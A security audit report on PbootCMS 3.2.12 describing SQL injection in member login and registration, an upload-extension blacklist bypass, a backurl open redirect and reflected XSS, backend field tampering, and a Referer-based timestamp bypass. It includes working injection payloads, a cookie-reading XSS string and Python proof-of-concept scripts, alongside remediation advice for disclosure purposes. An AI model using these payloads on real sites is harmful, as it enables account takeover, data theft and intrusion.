# PbootCMS 3.2.12 Security Audit Report

## Executive Summary

This report documents the results of a white-box security assessment of PbootCMS 3.2.12. The review combined static code analysis with controlled dynamic verification in a local Docker-based environment. The audit identified multiple high-impact vulnerabilities affecting authentication, registration, upload handling, redirect safety, backend access control, and API request validation.

The strongest submission candidates are:

- `VULN-01`: Frontend member login SQL injection allowing unauthenticated authentication bypass
- `VULN-02`: Frontend member registration SQL injection in duplicate-account checks
- `VULN-04`: Dangerous file upload due to incomplete extension blacklist
- `VULN-05`: Open redirect and reflected XSS via the `backurl` parameter
- `VULN-06`: Backend arbitrary field modification via `field` and `value`
- `VULN-08`: API timestamp validation bypass via spoofed `Referer`

## Scope

The assessment focused on the following application areas:

- Frontend member authentication and registration flows
- Backend administrative modification interfaces
- File upload handlers
- Redirect and JavaScript output sinks
- API authentication and request freshness checks
- Shared helper and model logic used by these flows

## Audit Methodology

### 1. Attack Surface Mapping

The review prioritized high-risk areas involving login, registration, database queries, upload handling, redirect behavior, backend mutation endpoints, and API trust logic.

### 2. Input Source Identification

User-controlled data sources were traced from:

- GET parameters
- POST parameters
- HTTP headers
- Upload filenames
- Upload file content

### 3. Dangerous Sink Analysis

Each tainted input was traced into sensitive operations such as:

- SQL query construction
- Dynamic field updates
- JavaScript output generation
- Redirect targets
- File upload validation and storage
- Security checks that rely on client-controlled headers

### 4. Validation of Existing Controls

Existing filters and helper functions were reviewed to determine whether they provided:

- Format validation only
- SQL escaping
- Parameter binding
- Contextual output encoding
- Authorization enforcement
- Replay protection

In multiple cases, filtering only restricted characters or keywords and did not provide real contextual security.

### 5. Call Chain Tracing

For each issue, the full execution chain was traced across:

- Controller layer
- Model layer
- Shared helper functions
- Database abstraction layer

### 6. Dynamic Verification

A local test environment was prepared using Docker with PHP 7.4, Apache, and SQLite. Proof-of-concept scripts were then used to compare:

- Baseline behavior
- Invalid input behavior
- Malicious payload behavior
- Response and redirect differences

### 7. Risk Evaluation

Each issue was assessed using exploitability, privilege requirements, user interaction, impact, and deployment assumptions.

## Test Environment

- Docker-based deployment
- PHP 7.4
- Apache
- SQLite

## Vulnerability Overview

| ID | Title | Severity | Status |
|---|---|---|---|
| VULN-01 | Frontend Member Login SQL Injection | Critical | Dynamically confirmed |
| VULN-02 | Frontend Member Registration SQL Injection | Critical | Statically confirmed |
| VULN-04 | Dangerous File Upload via Incomplete Blacklist | High | Statically confirmed with PoC workflow |
| VULN-05 | Open Redirect and Reflected XSS via `backurl` | High | Dynamically supported |
| VULN-06 | Backend Arbitrary Field Modification | High | Statically confirmed |
| VULN-08 | API Timestamp Validation Bypass | Medium | Statically confirmed |

## VULN-01: Frontend Member Login SQL Injection

### Title

PbootCMS 3.2.12 Member Login SQL Injection Allows Unauthenticated Authentication Bypass

### Vulnerability Type

- CWE-89: SQL Injection

### Severity

- Critical
- CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L
- Base Score: 9.8

### Overview

The frontend member login flow inserts the `username` parameter into SQL conditions without parameterization or safe escaping. A remote unauthenticated attacker can exploit this flaw to bypass authentication and log in as an arbitrary frontend member account.

### Audit Workflow

1. Reviewed `apps/home/controller/MemberController.php`.
2. Identified `post('username')` as attacker-controlled input.
3. Traced the value into `checkUsername()` and `login()`.
4. Followed the call chain into `apps/home/model/MemberModel.php` and `core/basic/Model.php`.
5. Confirmed that string-based `where()` conditions are concatenated directly into SQL.
6. Reviewed input filtering and confirmed the absence of SQL escaping or parameter binding.
7. Dynamically verified the issue using crafted SQL injection payloads.

### Affected Code Locations

File: `apps/home/controller/MemberController.php`

```php
$username = post('username');

if (! $this->model->checkUsername("username='$username' or useremail='$username' or usermobile='$username'")) {
    alert_back('用户账号不存在！');
}

if (! ! $login = $this->model->login("(username='$username' or useremail='$username' or usermobile='$username') AND password='$password'")) {
```

File: `apps/home/model/MemberModel.php`

```php
public function checkUsername($where)
{
    return parent::table('ay_member')->where($where)->find();
}
```

File: `core/basic/Model.php`

```php
} else {
    $this->sql['where'] .= $where . ')';
}
```

### Proof of Concept

```http
POST /member/login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin' OR '1'='1' -- &password=anything&checkcode=xxxx
```

### Embedded PoC Script

Source: `security_poc/register_and_sqli.py`

```python
# -*- coding: utf-8 -*-
"""Register a member, then test SQL injection login bypass"""
import requests

BASE = "http://localhost:8888"
S = requests.Session()
S.proxies = {"http": None, "https": None}
S.trust_env = False
S.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"

def sep(title):
    print("\n" + "=" * 64)
    print(f"  {title}")
    print("=" * 64)

sep("Step 1: Register a test member")
reg_url = f"{BASE}/index.php?member/register"
reg_data = {
    "username": "testuser001",
    "password": "Test123456",
    "rpassword": "Test123456",
    "checkcode": "",
}
r = S.post(reg_url, data=reg_data, timeout=10)
print(f"Register: HTTP {r.status_code}")
print(f"Response: {r.text[:200]}")

sep("Step 2: Verify normal login works")
login_url = f"{BASE}/index.php?member/login"
r2 = S.post(login_url, data={"username": "testuser001", "password": "Test123456", "checkcode": ""}, timeout=10)
print(f"Normal login: HTTP {r2.status_code}")
print(f"Response: {r2.text[:200]}")

sep("Step 3: SQL Injection Test")
payloads = [
    ("OR bypass with comment", "' OR '1'='1' -- ", "anything"),
    ("OR bypass inline", "' OR '1'='1", "anything"),
    ("UNION bypass", "' UNION SELECT 1,1,1,'a',1,1,1,1,1,1 -- ", "anything"),
]

for name, user, pwd in payloads:
    print(f"\n[*] Payload: {name}")
    r = S.post(login_url, data={"username": user, "password": pwd, "checkcode": ""}, timeout=10)
    print(f"HTTP {r.status_code}")
    print(r.text[:200])
```

### Impact

- Unauthenticated login as arbitrary frontend users
- Access to protected member data and functionality
- Potential account takeover and downstream abuse

### Remediation

- Replace dynamic SQL string construction with prepared statements
- Enforce parameter binding in all login-related queries
- Audit all raw string-based `where()` usage

## VULN-02: Frontend Member Registration SQL Injection

### Title

PbootCMS 3.2.12 Member Registration SQL Injection in Duplicate-Account Checks

### Vulnerability Type

- CWE-89: SQL Injection

### Severity

- Critical
- CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L
- Base Score: 9.8

### Overview

The registration flow performs duplicate-account checks by embedding attacker-controlled username, email, or mobile values into SQL conditions without parameterized queries.

### Audit Workflow

1. Reviewed the registration logic in `apps/home/controller/MemberController.php`.
2. Located duplicate-account checks for email, mobile, and username registration paths.
3. Traced each call into `checkUsername()` and then into the database abstraction layer.
4. Confirmed raw SQL string construction with user-controlled values.

### Affected Code Locations

File: `apps/home/controller/MemberController.php`

```php
if ($this->model->checkUsername("useremail='$useremail' OR username='$useremail'")) {

if ($this->model->checkUsername("usermobile='$usermobile' OR username='$usermobile'")) {

if ($this->model->checkUsername("username='$username' OR useremail='$username' OR usermobile='$username'")) {
```

### Proof of Concept

```http
POST /member/register HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=test' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19 -- &password=123456&rpassword=123456
```

### Embedded PoC Script

```python
import requests

url = "http://localhost:8888/index.php?member/register"
data = {
    "username": "test' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19 -- ",
    "password": "123456",
    "rpassword": "123456",
    "checkcode": "",
}
r = requests.post(url, data=data, timeout=10)
print(r.status_code)
print(r.text[:500])
```

### Impact

- Unauthorized data extraction from the database
- Possible disclosure of administrative password hashes
- Additional compromise depending on backend database behavior

### Remediation

- Replace all duplicate-check SQL with parameterized queries
- Centralize registration validation in a safe data access layer

## VULN-04: Dangerous File Upload via Incomplete Blacklist

### Title

PbootCMS 3.2.12 Dangerous File Upload Due to Incomplete Extension Blacklist

### Vulnerability Type

- CWE-434: Unrestricted Upload of File with Dangerous Type

### Severity

- High
- Suggested CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H
- Base Score: 8.8

### Overview

The file upload logic relies on an incomplete extension blacklist and omits several dangerous extensions such as `.pht`, `.phar`, `.php7`, `.cgi`, `.htaccess`, and `.user.ini`. In compatible server environments, this may allow upload of executable content or files that alter runtime behavior.

### Audit Workflow

1. Reviewed upload validation logic in `core/function/file.php`.
2. Extracted the blacklist and compared it against known dangerous script and configuration extensions.
3. Identified multiple omissions.
4. Reviewed the upload PoC workflow for runtime confirmation paths.

### Affected Code Location

File: `core/function/file.php`

```php
$black = array(
    'php', 'jsp', 'asp', 'vb', 'exe', 'sh', 'cmd',
    'bat', 'vbs', 'phtml', 'class',
    'php2', 'php3', 'php4', 'php5'
);
```

### Embedded PoC Script

Source: `security_poc/poc_upload_bypass.py`

```python
import requests
import io

BYPASS_EXTENSIONS = [
    ("pht", "Apache default PHP-mapped extension in some environments"),
    ("phar", "PHP archive file"),
    ("php7", "Alternate PHP extension"),
    ("phps", "PHP source extension in some setups"),
    ("shtml", "SSI server-side include"),
    ("cgi", "CGI script"),
    ("htaccess", "Apache override configuration file"),
    ("user.ini", "PHP per-directory configuration file"),
]

def test_upload_bypass(base_url, session, cookie=None):
    upload_url = base_url.rstrip("/") + "/member/upload"
    if cookie:
        session.headers["Cookie"] = cookie

    test_content = b"<?php echo 'PBOOTCMS_UPLOAD_TEST'; ?>"

    for ext, desc in BYPASS_EXTENSIONS:
        filename = f"test_poc.{ext}"
        files = {
            "upload": (filename, io.BytesIO(test_content), "application/octet-stream")
        }
        resp = session.post(upload_url, files=files, timeout=10)
        print(filename, resp.status_code, resp.text[:200])

session = requests.Session()
test_upload_bypass("http://localhost:8888", session)
```

### Impact

- Remote code execution in susceptible environments
- Upload of attacker-controlled files into web-accessible locations
- Possible server behavior manipulation through configuration files

### Remediation

- Use a strict allowlist for uploadable file types
- Store uploaded files outside the web root
- Disable script execution in upload directories

## VULN-05: Open Redirect and Reflected XSS via `backurl`

### Title

PbootCMS 3.2.12 Open Redirect and Reflected XSS via `backurl` Parameter

### Vulnerability Type

- CWE-601: URL Redirection to Untrusted Site
- CWE-79: Cross-Site Scripting

### Severity

- High
- Suggested CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
- Base Score: 6.1

### Overview

The member login flow accepts a `backurl` parameter and uses it directly as a redirect target after successful login. The same value is embedded in JavaScript output without proper encoding, enabling both open redirect and reflected XSS.

### Audit Workflow

1. Reviewed login success redirect handling in `apps/home/controller/MemberController.php`.
2. Traced `backurl` into `alert_location()` in `core/function/helper.php`.
3. Confirmed direct insertion into a JavaScript string assigned to `location.href`.
4. Built redirect and string-breaking payloads to verify exploitability.

### Affected Code Locations

File: `apps/home/controller/MemberController.php`

```php
if (! ! $backurl = get('backurl')) {
    alert_location('登录成功！', $backurl, 1);
}
```

File: `core/function/helper.php`

```php
echo '<script type="text/javascript">alert("' . clear_html_blank($info) . '");location.href="' . $url . '";</script>';
```

### Proof of Concept

Open redirect:

```text
/member/login?backurl=https://evil.example.com/phishing
```

Reflected XSS:

```text
/member/login?backurl=";alert(document.cookie);//
```

### Embedded PoC Script

Source: `security_poc/poc_xss_redirect.py`

```python
import requests
from urllib.parse import urljoin, quote

def test_open_redirect(base_url, session):
    test_url = urljoin(base_url, "/member/login?backurl=https://evil.example.com")
    resp = session.get(test_url, timeout=10)
    print(resp.status_code)
    print(resp.text[:500])

def test_xss_backurl(base_url, session):
    payload = '";alert(document.cookie);//'
    test_url = urljoin(base_url, f"/member/login?backurl={quote(payload)}")
    resp = session.get(test_url, timeout=10)
    print(resp.status_code)
    print(resp.text[:500])

session = requests.Session()
base_url = "http://localhost:8888"
test_open_redirect(base_url, session)
test_xss_backurl(base_url, session)
```

### Impact

- Phishing through post-login external redirects
- Arbitrary JavaScript execution in the victim browser
- Potential session theft or follow-on browser-based attacks

### Remediation

- Restrict redirect targets to relative internal paths or a strict allowlist
- Apply context-aware output encoding for JavaScript sinks
- Prefer server-side redirects instead of inline script construction

## VULN-06: Backend Arbitrary Field Modification

### Title

PbootCMS 3.2.12 Backend Arbitrary Field Modification via `field` and `value` Parameters

### Vulnerability Type

- CWE-284: Improper Access Control
- CWE-639: Authorization Bypass Through User-Controlled Key

### Severity

- High
- Suggested CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:L
- Base Score: 8.1

### Overview

A backend quick-modification feature accepts attacker-controlled `field` and `value` parameters and uses them to build update expressions. Because the code does not enforce an allowlist of editable attributes, a lower-privileged administrator may modify sensitive fields such as password hashes for other administrator accounts.

### Audit Workflow

1. Reviewed backend quick-edit patterns in administrative controllers.
2. Located a dynamic field update path in `apps/admin/controller/system/UserController.php`.
3. Confirmed that the `var` filter restricts characters but does not restrict semantic field selection.
4. Built an administrative takeover scenario using a known password hash.

### Affected Code Location

File: `apps/admin/controller/system/UserController.php`

```php
if (($field = get('field', 'var')) && ! is_null($value = get('value', 'var'))) {
    if ($this->model->modUser($ucode, "$field='$value',update_user='" . session('username') . "'")) {
```

### Proof of Concept

```http
GET /admin/User/mod?ucode=10002&field=password&value=14e1b600b1fd579f47433b88e8d85291
```

The supplied hash corresponds to `md5(md5('123456'))`.

### Impact

- Horizontal privilege abuse against peer administrators
- Potential administrative account takeover
- Unauthorized modification of sensitive user attributes

### Remediation

- Do not accept arbitrary field names from client input
- Enforce explicit allowlists of editable attributes
- Apply object-level and field-level authorization checks

## VULN-08: API Timestamp Validation Bypass

### Title

PbootCMS 3.2.12 API Timestamp Validation Bypass via Spoofed `Referer` Header

### Vulnerability Type

- CWE-345: Insufficient Verification of Data Authenticity

### Severity

- Medium
- Suggested CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N
- Base Score: 5.3

### Overview

The API timestamp freshness check is bypassed when the HTTP `Referer` header contains the site URL. Because `Referer` is client-controlled, an attacker can spoof it and avoid expiration enforcement.

### Audit Workflow

1. Reviewed API validation logic in `apps/common/ApiController.php`.
2. Identified the timestamp expiration condition.
3. Confirmed that stale timestamps are only rejected when the `Referer` check fails.
4. Determined that this behavior is bypassable by supplying a forged `Referer`.

### Affected Code Location

File: `apps/common/ApiController.php`

```php
if (strpos($_SERVER['HTTP_REFERER'], get_http_url()) === false && time() - $timestamp > 15) {
    json(0, '请求失败：接口时间戳验证失败！');
}
```

### Proof of Concept

```http
Referer: https://target-site.example/
```

Use the forged header together with an expired timestamp value.

### Impact

- Weakening of anti-replay protections
- Increased feasibility of replaying stale API requests

### Remediation

- Always validate timestamps independently of `Referer`
- Use nonce-based or signature-based anti-replay protections
- Treat `Referer` as untrusted metadata only

## Additional Findings Not Recommended as Primary CVE Submissions

### VULN-03: Obfuscated eval-Based Kernel Risk

The file `core/basic/Kernel.php` contains heavily obfuscated code involving `base64_decode` and `eval()`. This is a serious transparency and supply-chain concern, but stronger runtime evidence is needed before treating it as a primary submission candidate.

### VULN-07: Weak Password Hashing

The application uses `md5(md5($password))` without salting. This is cryptographically weak and should be replaced with `password_hash()` and `password_verify()`.

### VULN-09: CSRF Token Predictability Concern

The token generation approach relies on `uniqid(mt_rand(), true)` and double MD5. This is not cryptographically strong, but the current evidence is not sufficient for a strong standalone submission.

## Consolidated Remediation Guidance

- Replace all SQL string concatenation with prepared statements and bound parameters
- Remove raw string-based query construction for user-controlled input
- Replace upload blacklists with strict allowlists
- Disable execution in upload directories
- Restrict redirect targets to internal paths or approved destinations
- Apply contextual output encoding for JavaScript sinks
- Prohibit client-controlled field selection for backend updates
- Enforce field-level and object-level authorization
- Remove trust in spoofable headers such as `Referer` for security decisions
- Upgrade password hashing to `password_hash()` and `password_verify()`

## Evidence and Supporting Materials

Primary source:

- `SECURITY_AUDIT_REPORT.md`

PoC scripts:

- `security_poc/register_and_sqli.py`
- `security_poc/poc_sqli_login.py`
- `security_poc/poc_upload_bypass.py`
- `security_poc/poc_xss_redirect.py`

## Suggested Submission Strategy

Recommended standalone submissions:

- Login SQL injection
- Registration SQL injection
- Dangerous file upload
- `backurl` open redirect / reflected XSS
- Backend arbitrary field modification
- API timestamp validation bypass

If narrower issue separation is required, the `backurl` issue can be split into two entries: one for open redirect and one for reflected XSS.

## Researcher Notes

The strongest evidence currently supports `VULN-01`, `VULN-02`, `VULN-04`, `VULN-05`, `VULN-06`, and `VULN-08` as submission-ready issues.
